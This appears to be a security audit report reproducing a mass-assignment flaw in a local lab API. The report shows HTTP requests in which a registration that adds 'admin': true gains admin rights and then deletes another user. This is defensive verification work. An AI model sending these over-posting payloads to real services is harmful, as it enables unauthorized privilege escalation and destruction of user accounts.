# H3 Audit — Independent reproduction

**Hypothesis:** POST /users/v1/register accepts a client-supplied admin boolean and persists it, allowing privilege escalation at registration.  
**Class:** mass-assignment  
**Endpoint:** POST /users/v1/register  
**Auditor method:** independent live HTTP against http://localhost:5300  
**Verdict:** audited-confirmed

## Method (own design)

1. Register user A with body fields `username`, `password`, `email`, and **extra** `"admin": true` (not in the documented OpenAPI schema for this endpoint).
2. Register control user B with only the documented fields (no `admin`).
3. Confirm persistence via GET `/users/v1/_debug` (admin flag on each user).
4. Login as A; exercise admin-only DELETE `/users/v1/{username}`.
5. Login as B (non-admin); attempt the same DELETE and expect authorization failure.

Success criterion: A is stored with `admin: true` and can perform admin-only actions; B is `admin: false` and cannot.

## Observations

### 1. Mass-assignment registration (user A)

```http
POST /users/v1/register
Content-Type: application/json

{
  "username": "audit_admin_1785712316",
  "password": "AuditPass!1785712316",
  "email": "audit_admin_1785712316@audit.test",
  "admin": true
}
```

Response: HTTP 200  
`{"message": "Successfully registered. Login to receive an auth token.", "status": "success"}`

### 2. Control registration (user B)

```http
POST /users/v1/register
Content-Type: application/json

{
  "username": "audit_ctrl_1785712316",
  "password": "AuditPass!1785712316",
  "email": "audit_ctrl_1785712316@audit.test"
}
```

Response: HTTP 200 success.

### 3. Persistence check (`GET /users/v1/_debug`)

User A:

```json
{
  "admin": true,
  "email": "audit_admin_1785712316@audit.test",
  "password": "AuditPass!1785712316",
  "username": "audit_admin_1785712316"
}
```

User B:

```json
{
  "admin": false,
  "email": "audit_ctrl_1785712316@audit.test",
  "password": "AuditPass!1785712316",
  "username": "audit_ctrl_1785712316"
}
```

The client-supplied `admin: true` was persisted. Control without the field is non-admin.

### 4. Privilege escalation impact

Login as A yielded a JWT. Using that token:

```http
DELETE /users/v1/audit_ctrl_1785712316
Authorization: Bearer <token_for_audit_admin_1785712316>
```

Response: HTTP 200 `{"message": "User deleted.", "status": "success"}`  
(Admin-only operation succeeded.)

Login as control user B; same class of request against a disposable victim:

Response: HTTP 401 `{"status": "fail", "message": "Only Admins may delete users!"}`

## Conclusion

Independently reproduced. POST `/users/v1/register` accepts and persists a client-supplied `admin` boolean (mass assignment / over-posting). That flag grants full admin privileges (demonstrated via admin-only user deletion). Control registration without the field remains non-admin.
